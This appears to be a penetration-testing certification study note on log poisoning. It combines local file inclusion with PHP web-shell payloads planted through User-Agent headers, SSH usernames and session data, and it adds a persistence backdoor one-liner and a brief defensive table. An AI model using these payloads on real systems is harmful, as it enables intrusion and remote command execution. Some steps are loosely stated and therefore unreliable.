```markdown
---
tags:
  - cpts
  - penetration-testing
  - "log-poisoning"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Log Poisoning Techniques

> **🎯 Objective:** Understand and apply log poisoning techniques to achieve remote code execution.

---

## 📋 Overview

Log poisoning combines LFI with log file contamination to achieve remote code execution by injecting malicious code into log files that can later be included and executed. This technique requires an LFI vulnerability, control over logged data, and write permissions on the web server.

**Key Concepts:**
- **LFI (Local File Inclusion)**
- **Log Files Contamination**
- **Remote Code Execution**

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
curl -I http://target.com/ | grep -i set-cookie
```

### Service-Specific Enumeration
```bash
# Identify session file location
http://target.com/lfi.php?file=../../../../var/lib/php/sessions/sess_SESSIONID
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LFI vulnerability allowing access to log files | High impact on system integrity and confidentiality | Critical |
| Ability to control logged data (User-Agent, HTTP headers, SSH attempts) | Enables poisoning of critical logs | High |

### Misconfiguration Checklist
- [ ] Web server with write permissions to log files

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: PHP Session Poisoning
```bash
# Step 1: Identify session file location
curl -I http://target.com/ | grep -i set-cookie

# Step 2: Poison session data
http://target.com/lfi.php?file=../../../../var/lib/php/sessions/sess_SESSIONID&language=<?php system($_GET["cmd"]); ?>

# Step 3: Execute commands
http://target.com/lfi.php?file=../../../../var/lib/php/sessions/sess_SESSIONID&cmd=id
```

### Attack Vector 2: Apache/Nginx Access Log Poisoning
```bash
# Step 1: Identify log location
cat /etc/apache2/sites-enabled/000-default.conf

# Step 2: Poison User-Agent header
curl -s "http://target.com/" -H "User-Agent: <?php system(\$_GET['cmd']); ?>"

# Step 3: Execute via log inclusion
http://target.com/lfi.php?file=../../../../var/log/apache2/access.log&cmd=whoami
```

### Attack Vector 3: SSH Log Poisoning
```bash
# Step 1: Identify SSH log location
cat /etc/ssh/sshd_config

# Step 2: Poison SSH login attempts
for i in {1..5}; do ssh '<?php system($_GET["cmd"]); ?>'@target.com; done

# Step 3: Execute via log inclusion
http://target.com/lfi.php?file=../../../../var/log/auth.log&cmd=id
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Example command to escalate privileges
sudo -l
```

### Persistence & Lateral Movement
```bash
# Create a backdoor in logs for persistence
curl -H "User-Agent: <?php file_put_contents('shell.php', '<?php system(\$_GET[\"cmd\"]); ?>'); ?>" http://target.com/
```

---

## 🗺️ Exam Mental Model

```text
Log Poisoning -> LFI Vulnerability -> Control Over Logged Data -> Write Permissions on Web Server -> Inject Malicious Code into Logs -> Include and Execute via LFI
```

> [!SUCCESS] Log Poisoning Rule of Thumb
> Always ensure you can control the logged data before attempting to poison logs.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| PHP Session Poisoning | Monitor session files for unauthorized modifications | Restrict write permissions on session directories |
| Apache/Nginx Access Log Poisoning | Use intrusion detection systems (IDS) to monitor logs | Implement strict logging and access controls |
| SSH Log Poisoning | Regularly audit SSH logs for suspicious activity | Disable unnecessary services and limit user accounts |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. LFI vulnerabilities are critical for log poisoning.
> 2. Control over logged data is essential to inject malicious code into logs.
> 3. Write permissions on web server directories can be exploited to include and execute poisoned logs.

---

## 🔗 Related Topics

- [[LFI Vulnerabilities]]
- [[Web Server Hardening]]
- [[Intrusion Detection Systems]]

---

## 🧪 Practice

- [ ] HTB Room: Log Poisoning
- [ ] CTF Challenge: Web Exploitation
```

This structured format provides a comprehensive guide for understanding and applying log poisoning techniques in penetration testing scenarios.